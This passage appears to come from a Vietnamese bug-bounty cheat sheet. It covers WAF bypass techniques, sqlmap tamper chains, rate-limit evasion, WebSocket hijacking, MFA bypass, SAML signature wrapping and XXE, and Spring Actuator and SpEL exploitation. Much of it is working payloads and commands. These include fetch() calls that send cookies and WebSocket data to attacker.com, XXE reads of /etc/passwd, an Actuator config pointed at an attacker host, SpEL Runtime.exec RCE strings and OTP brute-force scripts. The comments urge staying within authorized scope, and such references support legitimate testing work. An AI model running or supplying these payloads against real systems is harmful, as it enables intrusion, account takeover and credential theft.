<!-- Sau giải mã, tên hàm/chuỗi có thể khác cách WAF nhìn; phải kiểm logic thực thi chứ không chỉ khớp từ khóa. -->
```

### Charset IBM037/EBCDIC

Giả thuyết là WAF chỉ xem UTF-8/ASCII còn IIS/backend có giải mã `charset=ibm037` trước khi xử lý ứng dụng. Khi hai tầng đọc khác nhau, bộ lọc có thể không thấy cùng nội dung với backend.

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded; charset=ibm037

# Body EBCDIC là mẫu đối chiếu WAF và decoder IIS, chỉ áp dụng khi backend hỗ trợ encoding đó.
```

```python
# Ví dụ dùng Python encode ibm037 cho body.
import urllib.parse
payload = "username=admin&password=test' OR '1'='1"
encoded = payload.encode('ibm037')
# Gửi đúng byte đã mã hóa trong POST body.
```

### Khác biệt parser JSON/XML, nghiên cứu WAFFLED 2025

Nguồn dẫn 557 biến thể JSON và 299 biến thể XML trong nghiên cứu với Cloudflare/ModSecurity/GCP Cloud Armor. Đây là số liệu nguồn nêu, không bảo đảm hiệu quả trên mọi triển khai.

**JSON:**

```http
# Thiếu Content-Type có thể làm bộ lọc và backend xử lý khác nhau.
POST /api/endpoint HTTP/1.1
Host: target.com
# Biến thể bỏ Content-Type.

{"username": "admin' OR '1'='1"}

# Byte NUL giữa tên field và dấu hai chấm có thể gây khác biệt parser JSON.
{"field1"\x00: "payload"}

# Biến thể thay dấu nháy bằng byte NUL để đối chiếu parser.
{\x00field1\x00: "value"}
```

**XML:**

```xml
<!-- Ký tự bổ sung ở chỗ đóng DOCTYPE nhằm kiểm sai khác parser. -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd"> ]X>
<foo>&xxe;</foo>

<!-- Mã hóa payload XML thành UTF-16. -->
<!-- Lệnh đổi encoding: iconv -f utf-8 -t utf-16 payload.xml > payload_utf16.xml. -->
<!-- Header tương ứng: Content-Type: text/xml; charset=utf-16. -->
<!-- Đối chiếu tầng WAF có giải charset giống parser XML không. -->
```

### Header bị proxy loại bỏ theo `Connection:`

Đưa tên header vào `Connection:` có thể khiến proxy trung gian bỏ header đó. Điểm cần kiểm tra là WAF và backend có dựa vào hai tập header khác nhau để quyết định quyền không. Ví dụ nguồn đưa X-Forwarded-For vào danh sách rồi giả định backend cho phép khi header biến mất; phải xác nhận hành vi cụ thể, không mặc nhiên coi thiếu XFF là được phép.

```http
GET /admin HTTP/1.1
Host: target.com
Connection: X-Forwarded-For, Keep-Alive
X-Forwarded-For: legitimate-IP
```

Nhóm header hop-by-hop trong nguồn:

```
Connection, Keep-Alive, Proxy-Authenticate, Proxy-Authorization,
TE, Trailer, Transfer-Encoding

Các header không thuộc nhóm chuẩn trên nhưng một số hệ thống vẫn có thể loại bỏ:
Authorization, Cookie, X-Forwarded-For, X-Real-IP
```

### NGINX và backend hiểu ký tự đường dẫn khác nhau

Các tổ hợp dưới được giữ theo phiên bản nguồn đã mô tả:

| Backend | NGINX | Ký tự | Ví dụ |
|---|---|---|---|
| Node.js/Express | 1.22.0+ | `\xA0`, NBSP | `/admin\xA0` |
| Node.js/Express | 1.16.1–1.20.2 | `\xA0`, `\x09`, `\x0C` | `/admin\x09` |
| Flask/Python | 1.22.0+ | `\x85`, `\xA0` | `/admin\x85` |
| Flask/Python | 1.16.1–1.20.2 | `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B` | `/admin\x0B` |
| Spring Boot | Nguồn ghi mọi bản; dấu ; với 1.20.2+ | `;`, `\x09` | `/admin;` |
| PHP-FPM | Nguồn không giới hạn | Path info `/index.php` | `/admin.php/index.php` |

```bash
# Backend Node.js và ký tự NBSP trong cách parse.
curl $'https://target.com/admin\xA0'

# Spring Boot và dấu chấm phẩy ở path.
curl 'https://target.com/admin;'

# PHP-FPM và cách hiểu PATH_INFO.
curl 'https://target.com/admin.php/index.php'
```

**ModSecurity:**

```
/foo%3f';alert(1);foo=         # %3f = ?, confuses path parser
/backup%2ebak                  # Biến thể nhằm đối chiếu quy tắc chặn hậu tố .bak.
```

**Spring Boot dùng suffix pattern trước v5.3:**

```
/admin.anything               # Có thể khớp /admin nếu cấu hình useSuffixPatternMatch áp dụng; cần kiểm phiên bản.
/admin.json
/admin.html
```

### Giới hạn tần suất: biến thể endpoint

Nếu bộ đếm lấy nguyên URL làm khóa, các đường tương đương có thể dùng bộ đếm khác nhau. Xác nhận thao tác backend vẫn giống nhau rồi mới kết luận đã vượt hạn mức.

```
/api/v1/login
/api/v2/login          # API version khác có thể dùng khóa đếm rate limit khác.
/api/v1/Login          # Đổi chữ hoa/thường.
/api/v1/login/         # Thêm dấu / cuối.
/api/v1/login%20       # Khoảng trắng URL-encode có thể được backend và bộ đếm giải khác nhau.
/api/v1/login?x=1     # Thêm tham số không ảnh hưởng nghiệp vụ để đối chiếu khóa đếm/cache.
/api/v1/login#anchor   # Fragment thường không được browser gửi tới server; kiểm luồng client nếu nguồn cho rằng nó ảnh hưởng bộ đếm.
```

Biến thể null byte/ký tự trong địa chỉ email dùng làm khóa:

```
/reset-password?email=victim@test.com%00
/reset-password?email=victim@test.com%0d
/reset-password?email=victim%2b1@test.com    # Alias + ở hộp thư Gmail thường cùng tới một inbox; chính sách dịch vụ khác có thể khác.
/reset-password?email=victim+abc@test.com    # Chuỗi địa chỉ khác nhưng có thể cùng hộp thư.
```

### Giới hạn tần suất ở tầng giao thức và thời gian

```bash
# HTTP/2 có nhiều stream trên một kết nối TCP; kiểm giới hạn theo request hay connection.
# Bộ đếm chỉ theo connection có thể bỏ sót số stream thực tế.
# Dùng Turbo Intruder trong Burp cho phép thử đồng thời được giới hạn.
curl --http2-prior-knowledge -d @requests.txt https://target.com/api/otp

# Sau WebSocket upgrade, message không còn là từng HTTP request; cần quota message riêng.
# Đối chiếu giới hạn message trên kết nối giữ lâu, không gây tải vượt phạm vi được phép.

# Alias GraphQL có thể gọi nhiều mutation trong một request tùy schema.
{
  attempt1: login(username: "admin", password: "pass1") { token }
  attempt2: login(username: "admin", password: "pass2") { token }
  attempt3: login(username: "admin", password: "pass3") { token }
  # Nguồn minh họa hơn 100 alias; dùng số nhỏ nhất đủ chứng minh điều kiện.
}

# Message trong gRPC stream hai chiều không phải từng HTTP request riêng.
# Giới hạn chỉ ở tầng HTTP có thể không đếm từng message gRPC.
```

Nguồn gợi ý gửi quanh thời điểm cửa sổ giới hạn được đặt lại để xem tổng số thao tác có vượt chính sách không. Một hướng khác là giãn request dưới ngưỡng phát hiện, ví dụ `ffuf -rate 1 -p 5`. Cần đọc đúng cơ chế cửa sổ/bộ đếm và giới hạn được chương trình cho phép.

### Tamper script của sqlmap

```bash
# Một phép tamper.
sqlmap -u "https://target.com/page?id=1" --tamper=space2comment

# Nhiều tamper được áp từ trái sang phải.
sqlmap -u "https://target.com/page?id=1" \
  --tamper=between,bluecoat,charencode,randomcase,space2comment \
  --random-agent --delay=2 --level=5 --risk=3
```

| Script | Cách biến đổi | Hệ nguồn gợi ý |
|---|---|---|
| `apostrophemask` | `'` → `＇` full-width | Nhiều hệ |
| `apostrophenullencode` | `'` → `%00%27` | Nhiều hệ |
| `base64encode` | Base64 toàn payload | Nhiều hệ |
| `between` | `>` → `NOT BETWEEN 0 AND` | MSSQL/MySQL/Oracle/PG |
| `bluecoat` | Dấu cách → `%09` | MySQL, BlueCoat SGOS |
| `chardoubleencode` | URL encode hai lần | Nhiều hệ |
| `charencode` | URL encode các ký tự | Nhiều hệ |
| `charunicodeencode` | Dạng `%uXXXX` | MSSQL/MySQL/ASP.NET |
| `commalesslimit` | `LIMIT 2,3` → `LIMIT 3 OFFSET 2` | MySQL |
| `equaltolike` | `=` → `LIKE` | MSSQL/MySQL |
| `greatest` | `>` → biểu thức `GREATEST()` | MySQL/Oracle/PG |
| `halfversionedmorekeywords` | Dấu cách → `/*!0` | MySQL |
| `lowercase` | Từ khóa thành chữ thường | Nhiều hệ |
| `modsecurityversioned` | `AND` → `/*!12345AND*/` | MySQL + ModSecurity |
| `modsecurityzeroversioned` | `AND` → `/*!0AND*/` | MySQL + ModSecurity |
| `multiplespaces` | Thêm nhiều dấu cách | Nhiều hệ |
| `nonrecursivereplacement` | `union` → `uniunionon` | Bộ lọc thay chuỗi một lần |
| `overlongutf8` | Mã hóa UTF-8 overlong | Phụ thuộc parser |
| `percentage` | `select` → `s%e%l%e%c%t` | MSSQL |
| `randomcase` | `INSERT` → `INseRt` | Nhiều hệ |
| `randomcomments` | Chèn `/**/` | MySQL |
| `securesphere` | Thêm `and '0having'='0having'` | Nhiều hệ |
| `space2comment` | Dấu cách → `/**/` | Nhiều hệ |
| `space2dash` | Dấu cách → `--\n` | MSSQL/SQLite |
| `space2hash` | Dấu cách → `%23\n` | MySQL |
| `space2mssqlblank` | Ký tự trắng được MSSQL nhận | MSSQL |
| `space2mysqlblank` | Ký tự trắng được MySQL nhận | MySQL |
| `space2plus` | Dấu cách → `+` | Nhiều hệ |
| `space2randomblank` | `%09/%0A/%0C/%0D` | Phụ thuộc parser |
| `symboliclogical` | `AND` → `%26%26`, `OR` → `\|\|` | Phụ thuộc DB |
| `unionalltounion` | `UNION ALL SELECT` → `UNION SELECT` | Nhiều hệ |
| `unmagicquotes` | `'` → `%bf%27` | MySQL, magic_quotes/GBK |
| `uppercase` | Từ khóa thành chữ hoa | Nhiều hệ |
| `versionedkeywords` | `union` → `/*!union*/` | MySQL |
| `xforwardedfor` | Thêm X-Forwarded-For ngẫu nhiên | Kiểm tra cách tin header |

Các tổ hợp theo WAF trong bản gốc:

```bash
# Ví dụ ModSecurity dùng OWASP CRS.
--tamper=modsecurityversioned,modsecurityzeroversioned,space2comment,randomcase

# Ví dụ Cloudflare theo bối cảnh nguồn năm 2025.
--tamper=space2comment,randomcase,charencode,between

# Ví dụ AWS WAF.
--tamper=between,charencode,chardoubleencode

# Ví dụ Imperva.
--tamper=randomcase,space2comment,equaltolike

# Các biến thể SQLi MySQL trước WAF, cần đối chiếu cụ thể.
--tamper=between,bluecoat,charencode,charunicodeencode,equaltolike,greatest,
         halfversionedmorekeywords,versionedkeywords,versionedmorekeywords

# Các biến thể SQLi MSSQL trước WAF, cần đối chiếu cụ thể.
--tamper=between,charencode,charunicodeencode,equaltolike,space2comment,
         space2dash,space2mssqlblank

# Nhóm biến thể khi chưa nhận diện WAF; chọn lọc phép thử thay vì gửi vô hạn.
--tamper=apostrophemask,base64encode,between,chardoubleencode,charencode,
         equaltolike,greatest,multiplespaces,nonrecursivereplacement,
         percentage,randomcase,space2comment,space2plus,unionalltounion,unmagicquotes
```

### Tùy chọn theo công cụ

**ffuf:**

```bash
# Giới hạn tốc độ theo chính sách chương trình và tín hiệu server.
ffuf -u https://target.com/FUZZ -w wordlist.txt \
  -rate 50          \   # Giới hạn ví dụ tối đa 50 request/giây, không thay rate limit được cấp phép.
  -p 0.1-0.5        \   # Chờ ngẫu nhiên 100–500 ms mỗi request theo ví dụ.
  -t 10                 # Số thread đồng thời; giảm để bớt tải/nhiễu.

# Đối chiếu các header khác nhau qua WAF.
ffuf -u https://target.com/FUZZ -w wordlist.txt \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1)" \
  -H "Referer: https://target.com/"

# Lọc trang chặn theo kích thước hoặc số từ, cần baseline đúng.
ffuf -u https://target.com/FUZZ -w wordlist.txt \
  -fc 403,429       \   # Lọc kết quả có status 403/429, không bỏ qua ý nghĩa rate limit khi chạy.
  -fw 97            \   # Ví dụ lọc body 97 từ của trang chặn.
  -fs 512               # Ví dụ lọc body 512 byte của trang chặn.

# Đối chiếu X-Forwarded-For với danh sách IP thử để kiểm trust proxy.
ffuf -u https://target.com/admin -w ips.txt \
  -H "X-Forwarded-For: FUZZ" -mc 200
```

**wfuzz:**

```bash
wfuzz -z file,wordlist.txt \
  --hc 403,429 \
  -t 5 \                 # Ví dụ năm thread để giảm tải.
  -s 0.5 \               # Chờ 0,5 giây giữa request.
  -H "X-Forwarded-For: 127.0.0.1" \
  https://target.com/FUZZ

# Đối chiếu nhiều header ở đường 403.
wfuzz -z file,headers.txt -H "FUZZ" --hc 403 https://target.com/admin
```

**nuclei:**

```bash
# Kiểm cách áp rate limit qua các biến thể request.
nuclei -u https://target.com \
  -rate-limit 10 \         # Ví dụ trần 10 request/giây.
  -bulk-size 5 \           # Năm host mỗi nhóm template theo cấu hình mẫu.
  -c 5 \                   # Năm template chạy đồng thời theo cấu hình mẫu.
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "User-Agent: Mozilla/5.0"

# Nhận diện WAF trước.
nuclei -u https://target.com -t http/technologies/waf-detect.yaml

# Header tùy chỉnh áp cho các request.
nuclei -u https://target.com \
  -H "Referer: https://target.com/" \
  -H "X-Forwarded-For: 127.0.0.1"
```

### Tiện ích Burp Suite

| Tiện ích | Chức năng | Nguồn |
|---|---|---|
| nowafpls | Chèn dữ liệu đệm vào JSON/XML/URL/multipart/GraphQL để thử giới hạn phần WAF kiểm tra | assetnote/nowafpls |
| nowafplsV2 | Tự thêm dữ liệu đệm khi Active Scanner/DAST chạy | irwankusuma/nowafplsV2 |
| WAF Bypadd | Đệm request để thử trần kiểm tra nội dung | PortSwigger/waf-bypadd |
| HTTP Smuggler | Kiểm tra desync CL.TE/TE.CL/TE.TE | nccgroup/BurpSuiteHTTPSmuggler |
| Hackvertor | Biến đổi nhiều lớp URL/HTML/Unicode/Base64 ngay trong request | PortSwigger BApp Store |
| Param Miner | Tìm tham số ẩn/chưa có tài liệu | PortSwigger BApp Store |
| IP Rotate | Đổi IP nguồn qua AWS API Gateway | PortSwigger BApp Store |
| Chunked Coding Converter | Chuyển request sang Transfer-Encoding chunked | BApp Store/c0ny1 |
| SAMLRaider | Kiểm tra XSW, bỏ chữ ký, XXE trong SAML | BApp Store |

## Payload WebSocket

### Quyền trên tài khoản/channel

```javascript
// Thử quyền subscribe kênh của tài khoản kiểm thử khác.
{"action": "subscribe", "channel": "user_VICTIM_ID_HERE"}
{"action": "get_history", "userId": "VICTIM_UUID"}
{"action": "getProfile", "id": 2}
{"action": "admin.listUsers"}
{"action": "admin.getToken", "userId": "1"}
```

### Chiếm kết nối từ origin khác, CSWSH

```html
<!-- Trang PoC ngoài để kiểm Origin và việc cookie phiên đi kèm WebSocket; chỉ xác nhận khi đọc được dữ liệu ngoài quyền. -->
<script>
var ws = new WebSocket('wss://target.com/ws');
// Browser có thể gửi cookie theo chính sách phiên thực tế, cần kiểm cùng bối cảnh.
ws.onopen = () => ws.send(JSON.stringify({action:"getProfile"}));
ws.onmessage = (e) => fetch('https://attacker.com/?d='+encodeURIComponent(e.data));
</script>
```

### Kiểm tra Origin

```bash
# Origin ngoài nên bị từ chối nếu chức năng yêu cầu; CSWSH cần thêm bằng chứng quyền và dữ liệu.
wscat -c "wss://target.com/ws" -H "Origin: https://evil.com"
wscat -c "wss://target.com/ws" -H "Origin: null"
wscat -c "wss://target.com/ws" -H "Origin: https://target.com.evil.com"
```

### Chèn dữ liệu qua message

```javascript
// XSS trong hệ thống chat/thông báo, cần xác nhận thực thi ở phía nhận.
{"message": "<img src=x onerror=fetch('https://attacker.com?c='+document.cookie)>"}

// Phép thử SQL injection.
{"action": "search", "query": "' OR 1=1--"}

// Phép thử SSRF nếu server thật sự tải URL từ message.
{"action": "preview", "url": "http://169.254.169.254/latest/meta-data/"}
```

## Vượt MFA/2FA

### 1. Dò OTP khi không giới hạn số lần

```bash
# Nguồn minh họa không gian OTP sáu chữ số; chỉ thử số lượng/tài khoản được phép.
ffuf -u "https://target.com/api/verify-otp" \
  -X POST \
  -H "Content-Type: application/json" \
  -H "Cookie: session=YOUR_SESSION" \
  -d '{"otp":"FUZZ"}' \
  -w <(seq -w 000000 999999) \
  -fc 400,429 \
  -t 5

# Đối chiếu rate limit có gắn đúng tài khoản khi đổi session token không.
# Đối chiếu batch GraphQL có được tính từng lần thử, không chỉ mỗi HTTP request.
```

### 2. Dùng lại OTP chưa bị vô hiệu hóa

Xin OTP (ví dụ `123456`), dùng thành công, đăng xuất rồi đăng nhập lại. Kiểm tra cùng mã có còn được nhận, hoặc mã của phiên trước có dùng cho phiên mới được không. Ghi rõ thời hạn mã và tài khoản/phiên đã dùng.

### 3. Sửa phản hồi phía client

Nhập OTP sai, chặn phản hồi trong Burp và đổi `{"success": false, "message": "Invalid OTP"}` thành `{"success": true}`; nguồn còn gợi ý 401→200 hoặc đổi redirect `/failed`→`/dashboard`. Sau đó phải gọi một API cần MFA để kiểm tra server đã cấp quyền thật hay chỉ giao diện hiển thị thành công.

### 4. Mã có thể dự đoán

```python
import requests, time

# OTP ở một số hệ phụ thuộc thời gian:
for t_offset in range(-30, 31):  # Đối chiếu cửa sổ lệch thời gian ±30 giây theo thiết kế TOTP thực tế.
    totp_value = generate_totp(secret, time.time() + t_offset)
    r = requests.post("https://target.com/api/mfa", json={"otp": totp_value})
    if r.status_code == 200:
        print(f"VALID at offset {t_offset}s: {totp_value}")
        break
```

### 5. Backup code không giới hạn số lần thử

```bash
# Mã dự phòng tám ký tự chữ/số thường có không gian lớn hơn mã sáu số; phải tính theo alphabet và độ ngẫu nhiên thật.
# Kiểm rate limit của endpoint backup code bằng dữ liệu thử, không dò trên tài khoản thật ngoài quyền.
```

Đánh giá không gian mã từ định dạng thực tế; dòng chú thích gốc so “8 ký tự chữ-số” nhỏ hơn “6 chữ số” không đúng nếu dùng toàn bộ tập chữ-số. Không dùng nhận định đó để ước lượng độ khó dò.

### 6. Bỏ qua hẳn bước MFA

```bash
# Sau username/password, ứng dụng cấp cookie tiền MFA trong luồng mẫu.
# Đối chiếu việc truy cập dashboard khi chưa hoàn thành /mfa/verify.
# Nếu phiên tiền MFA đã vào được tài nguyên yêu cầu MFA, có thể là lỗi luồng auth.

# Đối chiếu dùng lại cookie MFA trong phiên/browser khác với cách hệ thống thiết kế bảo vệ phiên.
# Kiểm trạng thái hoàn tất MFA gắn với đúng phiên/xác thực cần thiết không.
```

### 7. Race tại bước xác minh MFA

```python
import asyncio, aiohttp

# Hai yêu cầu xác minh MFA gần đồng thời trong tài khoản thử.
# Cả hai thành công chưa tự là ATO; cần chứng minh chiếm được phiên/quyền ngoài dự kiến.
async def verify(session, otp):
    async with session.post("https://target.com/api/mfa/verify",
                            json={"otp": otp}) as r:
        return await r.json()

async def race():
    async with aiohttp.ClientSession(cookies={"session": "YOUR_SESSION"}) as s:
        results = await asyncio.gather(verify(s, "123456"), verify(s, "123456"))
        print(results)

asyncio.run(race())
```

## SAML

### 1. Bọc lại chữ ký XML để đánh lừa bên xử lý (XML Signature Wrapping)

```xml
<!-- Assertion hợp lệ gốc: -->
<saml:Assertion ID="legit">
  <NameID>user@company.com</NameID>
  <ds:Signature>VALID_SIGNATURE_OVER_legit</ds:Signature>
</saml:Assertion>

<!-- XSW: thêm assertion thử trước/sau assertion được ký để kiểm parser chọn dữ liệu nào. -->
<!-- Mẫu lỗi: verifier ký kiểm #legit nhưng ứng dụng xử lý #evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>     <!-- Do kẻ tấn công kiểm soát -->
  </saml:Assertion>
  <saml:Assertion ID="legit">              <!-- Assertion gốc vẫn hợp lệ -->
    <NameID>user@company.com</NameID>
    <ds:Signature>VALID_SIGNATURE</ds:Signature>
  </saml:Assertion>
</saml:Response>
```

### 2. Chú thích trong NameID

```xml
<!-- Dữ liệu gốc trong ví dụ: user@company.com. -->
<!-- Biến thể được chèn trong ví dụ: -->
<NameID>admin<!---->@company.com</NameID>
<!-- Sau bỏ comment, một parser có thể nhìn admin@company.com; cần đối chiếu đúng chuỗi đầu vào. -->
<!-- Verifier SAML nhìn phần user@company.com theo cách parse của ví dụ. -->
<!-- Ứng dụng có thể nhìn admin@company.com nếu parser/nguồn lấy dữ liệu khác. -->
```

### 3. Xóa/thay phần chữ ký

Lấy `SAMLResponse`, giải mã Base64, xóa hoặc sửa `<Signature>`, thay NameID bằng tài khoản thử phù hợp rồi mã hóa và gửi lại. Chỉ xác nhận lỗi khi server chấp nhận assertion không được ký hợp lệ và cấp danh tính/quyền tương ứng.

### 4. Thực thể XML bên ngoài trong assertion (XXE)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Response>
  <saml:Assertion>
    <NameID>&xxe;</NameID>
  </saml:Assertion>
</saml:Response>
```

### Công cụ

```bash
# SAMLRaider là extension Burp hỗ trợ các phép thử SAML/XSW.
# Cài từ BApp Store, thu SAMLResponse của phiên thử rồi chọn SAML Raider.

# Thủ công: giải mã, sửa dữ liệu thử rồi mã hóa lại.
echo "BASE64_SAML_RESPONSE" | base64 -d | xmllint --format - > saml.xml
# Chỉnh file saml.xml trong môi trường thử.
cat saml.xml | base64 -w0  # Mã hóa lại.
```

## Tên mẫu của tomnomnom/gf

```bash
# Nguồn cài gf: https://github.com/tomnomnom/gf.
# Cách dùng: cat urls.txt | gf PATTERN.

gf xss          # Tham số gợi ý XSS.
gf ssrf         # Tham số gợi ý SSRF.
gf idor         # Tham số gợi ý IDOR.
gf sqli         # Tham số gợi ý SQLi.
gf redirect     # Tham số gợi ý redirect mở.
gf lfi          # Tham số liên quan đọc/include file cục bộ.
gf rce          # Tham số gợi ý đầu vào tới thực thi lệnh.
gf ssti         # Tham số gợi ý template injection.
gf debug_logic  # Tham số debug/logic.
gf secrets      # Mẫu secret/token.
gf upload-fields # Tham số upload file.
gf cors         # Tham số liên quan CORS.
```

## Những trường hợp thường bị từ chối khi gửi độc lập

Bản gốc dùng tiêu đề tuyệt đối “luôn bị từ chối”. Nên đọc danh sách này như bộ lọc chất lượng của quy trình: thiếu tác động đã chứng minh thì chưa đủ để gửi; tiêu chí cuối cùng vẫn thuộc chương trình.

- Thiếu CSP/HSTS/X-Frame-Options hoặc header bảo mật khác; thiếu SPF/DKIM/DMARC.
- Chỉ có GraphQL introspection; banner/phiên bản mà không có PoC CVE hoạt động.
- Clickjacking trên trang không có hành động nhạy cảm; tabnabbing; CSV injection chưa chứng minh thực thi mã.
- CORS wildcard chưa có PoC lấy dữ liệu bằng thông tin phiên.
- Logout CSRF; self-XSS chỉ tác động tài khoản của chính người thử; open redirect chưa nối được với OAuth/ATO.
- OAuth `client_secret` trong ứng dụng mobile được thiết kế là public client.
- SSRF chỉ thấy DNS callback mà chưa chứng minh truy cập dịch vụ/dữ liệu có tác động.
- Host-header injection chưa có PoC đầu độc liên kết đặt lại mật khẩu.
- Thiếu rate limit ở form không nhạy cảm như tìm kiếm/liên hệ, hoặc chỉ bị Cloudflare chặn khi thử đăng nhập.
- Phiên chưa hủy khi logout hoặc cho phép nhiều phiên, nhưng chưa có tác động đáp ứng chính sách.
- IP nội bộ trong thông báo lỗi; mixed content; cipher TLS yếu; riêng việc thiếu cờ HttpOnly/Secure.
- Liên kết ngoài hỏng; autocomplete ở ô mật khẩu.
- Pre-account takeover: nguồn ghi thường bị từ chối nếu thiếu các điều kiện rất cụ thể.

Xem phần **CSS Injection** trong `web2-vuln-classes` nếu cần mẫu overlay clickjacking cho một hành động nhạy cảm thực sự.

## Chỉ có giá trị khi chứng minh đủ chuỗi tác động

Mức độ dưới là ví dụ của nguồn, cần chấm theo điều kiện thực tế:

| Dấu hiệu ban đầu | Cần chứng minh thêm | Kết quả nguồn kỳ vọng |
|---|---|---|
| Open redirect | Lấy OAuth code qua `redirect_uri` | ATO, nguồn ghi Critical |
| Clickjacking | PoC thực hiện hành động nhạy cảm, không chỉ hiện trang login | Medium |
| CORS quá rộng | Request mang phiên thực sự làm lộ dữ liệu | High |
| CSRF | Thay email/chuyển tiền hay hành động nhạy cảm tương đương | High |
| Vượt rate limit | Dò OTP/token thành công | Medium/High |
| SSRF chỉ có DNS | Truy cập được dịch vụ nội bộ và dữ liệu | Medium |
| Host header | Liên kết reset trong email dùng host do người gửi chọn | High |
| Prompt injection | Đọc dữ liệu người khác, đưa dữ liệu ra ngoài hoặc thực thi mã | High |
| Liệt kê S3 | Lấy bundle JS chứa API key/OAuth secret có giá trị | Medium/High |
| Self-XSS | CSRF kích hoạt được trên nạn nhân | Medium |
| Subdomain takeover | Subdomain đó được đăng ký làm OAuth redirect_uri và chuỗi hoạt động | Critical |
| GraphQL introspection | Mutation vượt quyền hoặc IDOR qua `node()` | High |

**Chạy được chuỗi từ đầu đến cuối rồi mới báo cáo.** Không gửi A với câu “có thể nối B” khi B chưa được xác nhận.

## Danh sách từ trong `~/wordlists/`

| Tệp | Nội dung |
|---|---|
| `common.txt` | Tệp và thư mục thường gặp |
| `params.txt` | Tên tham số như id, user_id, file |
| `api-endpoints.txt` | Đường dẫn API như /api/v1/users |
| `dirs.txt` | Tên thư mục |
| `sensitive.txt` | Đường dẫn nhạy cảm: .env, config.json, backup… |

### Các đường dẫn mẫu để tìm kiếm

```bash
# Tên file có thể chứa dữ liệu nhạy cảm.
/.env
/.git/config
/config.json
/credentials.json
/backup.sql
/dump.sql
/.DS_Store
/robots.txt
/sitemap.xml
/.well-known/security.txt

# Đường trang quản trị.
/admin
/admin/login
/administrator
/wp-admin
/manager
/console
/dashboard
/panel

# Tìm endpoint API.
/api
/api/v1
/api/v2
/graphql
/graphiql
/swagger
/swagger-ui.html
/api-docs
/openapi.json
/v1
/v2
```

## Từ dấu hiệu framework đến PoC cụ thể

Recon giúp nhận diện công nghệ; phần này nối dấu hiệu đó với phép thử và điều kiện xác nhận lỗi. **Banner phiên bản chưa đủ**: cần đúng dải phiên bản bị ảnh hưởng và PoC có kết quả, như secret thật hoặc đầu ra lệnh. Có thể đối chiếu header `Server`/`X-Application-Context`, trang lỗi, `/META-INF/MANIFEST.MF`, `*.js.map`, `/package.json`, `/composer.json`, `/pom.xml`.

### Chọn phần cần đọc

| Dấu hiệu | Phần tương ứng | Tác động tối đa nguồn hướng tới nếu xác nhận đủ |
|---|---|---|
| `X-Application-Context`, `/actuator`, Whitelabel | Spring Boot Actuator | Secret heapdump hoặc RCE qua env |
| Spring có đầu vào đi vào biểu thức | Spring SpEL | RCE |
| Spring Cloud Gateway, `/actuator/gateway` | Spring Cloud Gateway | RCE |
| Java ghi log dữ liệu người dùng | Log4Shell | JNDI/RCE tùy điều kiện |
| Java API JSON nhận `@type` | Fastjson/Jackson AutoType | Deserialization/RCE |
| `PHPSESSID`, route `?s=`, lỗi có namespace think | ThinkPHP | RCE |
| Traceback Werkzeug, `/console` | Flask/Werkzeug | Lộ debug/RCE |
| `Apache-Coyote`, `/manager/html`, `JSESSIONID` | Tomcat Manager | Quản trị server/RCE |
| URL .action/.do, trace Struts | Struts2 OGNL | RCE |
| `/control/main`, chữ OFBiz | Apache OFBiz | RCE |
| `X-Confluence-Request-Time`, `/wiki`, footer Atlassian | Confluence OGNL | RCE |

### Spring Boot Actuator

Nhận diện bằng `X-Application-Context`, Whitelabel Error Page hoặc `/actuator` trả danh mục link JSON.

```bash
# Liệt kê Actuator qua base path cũ/mới để đối chiếu endpoint mở.
for p in env health info heapdump mappings configprops gateway threaddump beans; do
  for base in /actuator /; do
    curl -s -o /dev/null -w "%{http_code} ${base}${p}\n" "https://target.com${base}${p}"
  done
done
# 200 tại actuator/env hoặc heapdump là lead, cần đọc loại nội dung và quyền.
```

**Heapdump có thể chứa secret:**

```bash
# Heap JVM có thể chứa secret; chỉ lấy và xem lượng dữ liệu được phép, bảo vệ bản thu.
curl -s "https://target.com/actuator/heapdump" -o heap.hprof   # Nguồn ước lượng heap 50–500 MB trong ví dụ, dung lượng thật có thể khác.
strings heap.hprof | grep -iE 'password|secret|aws_|api[_-]?key|jdbc:|authorization|bearer ' | sort -u
# Heap có thể chứa credential DB/AWS và URL dịch vụ nội bộ,
# cookie hoặc token phiên. Không tách báo cáo trùng nguyên nhân chỉ vì có nhiều secret; tuân quy định chương trình.
```

**Ghi `/env` dẫn tới RCE ở một số Boot 1.x/2.x cũ khi cho POST:**

```bash
# 1. Đối chiếu cấu hình có cho tải XML/YAML ngoài vào luồng tạo bean không.
curl -s "https://target.com/actuator/env" -X POST -H "Content-Type: application/json" \
  -d '{"name":"spring.cloud.bootstrap.location","value":"http://ATTACKER/x.yml"}'
# 2. Refresh có thể nạp lại cấu hình; chuỗi deserialization/SpEL/RCE còn phụ thuộc phiên bản và dependency.
curl -s "https://target.com/actuator/refresh" -X POST
```

Đủ cơ sở báo cáo khi lấy được thông tin xác thực còn giá trị hoặc chứng minh thực thi mã. Chỉ mở `/actuator/health`, hoặc `/env` che hết giá trị bằng `******`, chưa có tác động tương đương.

### Chèn biểu thức Spring SpEL

Tìm tham số đi vào biểu thức trong route condition, `@Value`, bộ dựng truy vấn hoặc template lỗi.

```bash
# Đối chiếu đánh giá phép toán; cú pháp ${...} và #{...} có thể do các engine khác nhau xử lý.
curl -s "https://target.com/path?x=%23%7B7*7%7D"        # #{7*7} thành 49 là tín hiệu biểu thức ở ngữ cảnh tương ứng, chưa tự chứng minh RCE.
curl -s "https://target.com/path?x=%24%7B7*7%7D"        # ${7*7} thành 49 cần xác định parser/ngữ cảnh, không mặc định chỉ là placeholder hoặc luôn là SpEL.
```

Đừng gộp mọi biểu thức thành SpEL: `${7*7}` trả 49 có thể thuộc cơ chế placeholder/template khác và không hỗ trợ `T(...)`. Cần xác nhận nơi xử lý SpEL thật như `#{...}` hoặc `SpelExpressionParser.parseExpression()` với dữ liệu người dùng.

```java
#{T(java.lang.Runtime).getRuntime().exec('id')}
#{T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/bash","-c","id"})}
#{T(org.springframework.cglib.core.ReflectUtils).defineClass(...)}            // Thử cách khác khi Runtime bị chặn
